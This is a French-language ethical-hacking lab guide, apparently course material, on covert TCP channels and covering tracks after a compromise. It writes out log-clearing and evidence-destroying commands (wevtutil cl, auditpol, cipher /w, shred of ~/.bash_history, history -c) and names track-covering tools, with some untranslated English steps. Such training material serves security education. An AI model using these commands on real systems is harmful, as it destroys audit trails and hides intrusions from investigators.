Les réseaux utilisent des autorisations de contrôle d'accès au réseau pour autoriser ou refuser le trafic qui les traverse. Le tunneling est utilisé pour contourner les règles de contrôle d'accès des pare-feu, IDS, IPS et proxy Web pour autoriser certains trafics. Des canaux cachés peuvent être créés en insérant des données dans les champs inutilisés des en-têtes de protocole. Il existe de nombreux champs inutilisés ou mal utilisés dans TCP ou IP sur lesquels des données peuvent être envoyées pour contourner les pare-feu.

Le programme Covert_TCP manipule l'en-tête TCP/IP des paquets de données pour envoyer un fichier un octet à la fois depuis n'importe quel hôte vers une destination. Il peut agir comme un serveur ainsi que comme un client et peut être utilisé pour cacher les données transmises à l'intérieur d'un en-tête IP. Ceci est utile pour contourner les pare-feu et envoyer des données avec des paquets d'apparence légitime qui ne contiennent aucune donnée à analyser par les renifleurs.

Un hacker éthique professionnel ou un testeur de stylo doit comprendre comment transporter le trafic secret à l'intérieur des champs inutilisés des en-têtes TCP et IP.

Ici, nous allons utiliser Covert_TCP pour créer un canal secret entre les deux machines. 

## Atelier 4 : Effacer les journaux pour masquer les preuves de compromission 
Dans les ateliers précédents, vous avez vu différentes étapes suivies par les attaquants au cours du cycle de vie du piratage du système. Ils commencent par accéder au système, augmenter les privilèges, exécuter des applications malveillantes et masquer des fichiers. Cependant, pour conserver plus longtemps leur accès au système cible et éviter d'être détectés, ils doivent effacer toute trace de leur intrusion. Il est également essentiel d'éviter un traçage et d'éventuelles poursuites pour piratage.

La dernière étape d'un hacker éthique professionnel et d'un testeur d'intrusion dans le piratage du système consiste à supprimer toutes les pistes ou traces d'intrusion résultantes sur le système cible. L'une des principales techniques pour atteindre cet objectif consiste à manipuler, désactiver ou effacer les journaux système. Une fois que vous avez accès au système cible, vous pouvez utiliser les utilitaires système intégrés pour désactiver ou altérer les mécanismes de journalisation et d'audit du système cible.

Cet atelier montrera comment les journaux système peuvent être effacés, manipulés, désactivés ou effacés à l'aide de différentes méthodes. 

**Présentation de la suppression des journaux**

Pour ne pas être détectés, les intrus doivent effacer toute preuve de compromission de la sécurité du système. Pour ce faire, ils peuvent modifier ou supprimer des journaux dans le système à l'aide de certains utilitaires d'effacement des journaux, supprimant ainsi toute preuve de leur présence.

Les différentes techniques utilisées pour effacer les preuves de compromission de la sécurité sont les suivantes :

    **Désactiver l'audit**  : désactive les fonctionnalités d'audit du système cible
    **Clearing Logs** : efface et supprime les entrées du journal système correspondant aux activités de compromis de sécurité
   ** Manipulation des journaux ** : manipulez les journaux de manière à ce qu'un intrus ne soit pas pris dans des actions illégales
  **  réseau **: utilisez des techniques telles que les shells HTTP inversés, les tunnels ICMP inversés, le tunneling DNS et les paramètres TCP pour couvrir les pistes sur le réseau.
    **pistes sur le système d'exploitation**  : utilisez les flux NTFS pour masquer et couvrir les fichiers malveillants dans le système cible
    **Suppression de fichiers**  : utilisez des outils de ligne de commande tels que Cipher.exe pour supprimer les données et empêcher leur récupération future.
    **Désactivation de la fonctionnalité Windows**  : désactivez les fonctionnalités Windows telles que l'horodatage du dernier accès, l'hibernation, la mémoire virtuelle et les points de restauration du système pour couvrir les pistes

### Tâche 1 : Afficher, activer et effacer les stratégies d'audit à l'aide d'Auditpol
Auditpol.exe est l'utilitaire de ligne de commande permettant de modifier les paramètres de sécurité d'audit au niveau des catégories et des sous-catégories. Vous pouvez utiliser Auditpol pour activer ou désactiver l'audit de sécurité sur des systèmes locaux ou distants et pour ajuster les critères d'audit pour différentes catégories d'événements de sécurité.

En temps réel, dès que les intrus obtiennent des privilèges administratifs, ils désactivent l'audit à l'aide de auditpol.exe. Une fois leur mission terminée, ils réactivent l'audit en utilisant le même outil (audit.exe).

Ici, nous utiliserons Auditpol pour afficher, activer et effacer les politiques d'audit. 

### Tâche 2 : Effacer les journaux de la machine Windows à l'aide de divers utilitaires 
Le fichier journal du système contient des événements consignés par les composants du système d'exploitation. Ces événements sont souvent prédéterminés par le système d'exploitation lui-même. Les fichiers journaux du système peuvent contenir des informations sur les modifications de périphérique, les pilotes de périphérique, les modifications du système, les événements, les opérations et d'autres modifications.

Divers utilitaires Windows peuvent être utilisés pour effacer les journaux système, tels que Clear_Event_Viewer_Logs.bat, wevtutil et Cipher. Ici, nous utiliserons ces utilitaires pour effacer les journaux de la machine Windows. 

`Type wevtutil el and press Enter to display a list of event logs.`

`Now, type wevtutil cl [log_name] (here, we are clearing system logs) and press Enter to clear a specific event log.`

In Command Prompt, type cipher /w:[Drive or Folder or File Location] and press Enter to deleted files in a specific drive, folder, or file.

    Here, we are encrypting the deleted files on the C: drive. You can run this utility on the drive, folder, or file of your choice.

### Tâche 3 : Effacer les journaux des machines Linux à l'aide du shell BASH
Le BASH ou Bourne Again Shell est un shell compatible sh qui stocke l'historique des commandes dans un fichier appelé bash history. Vous pouvez afficher l'historique des commandes enregistrées à l'aide de la commande more ~/.bash_history. Cette fonctionnalité de BASH est un problème pour les pirates, car les enquêteurs pourraient utiliser le fichier bash_history pour suivre l'origine d'une attaque et connaître les commandes exactes utilisées par l'intrus pour compromettre le système.

Ici, nous allons effacer les journaux d'événements de la machine Linux à l'aide du shell BASH. 

_Tapez export HISTSIZE=0 et appuyez sur Entrée pour empêcher le shell BASH d'enregistrer l'historique.

    HISTSIZE : détermine le nombre de commandes à enregistrer, qui sera mis à 0.
_

_history -c et appuyez sur Entrée pour effacer l'historique stocké.

    Cette commande est une alternative efficace à la commande de désactivation de l'historique ; avec history -c , vous avez la possibilité de réécrire ou de revoir les commandes utilisées précédemment.
_

_ vous pouvez également utiliser la history -w pour supprimer l'historique du shell actuel, sans affecter l'historique des commandes des autres shells. _

_Tapez shred ~/.bash_history et appuyez sur Entrée pour broyer le fichier historique, rendant son contenu illisible.

    Cette commande est utile dans les cas où un enquêteur localise le fichier ; à cause de cette commande, ils ne pourraient pas lire le contenu du fichier historique.
_

_Vous pouvez utiliser toutes les commandes mentionnées ci-dessus dans une seule commande en lançant shred ~/.bash_history && cat /dev/null > .bash_history && history -c && exit . _

### Tâche 4 : Effacer les journaux de la machine Windows à l'aide de CCleaner 

CCleaner est un outil d'optimisation, de confidentialité et de nettoyage du système. Il vous permet de supprimer les fichiers inutilisés et de nettoyer les traces des détails de navigation Internet du PC cible. Avec cet outil, vous pouvez très facilement effacer vos traces.

Ici, nous allons utiliser CCleaner pour effacer les journaux système de la machine Windows. 

Vous pouvez également utiliser d'autres outils de couverture de piste tels que DBAN (https://dban.org), Privacy Eraser (https://www.cybertronsoft.com), Wipe (https://privacyroot.com) et BleachBit ( https://www.bleachbit.org) pour effacer les journaux sur la machine cible. 
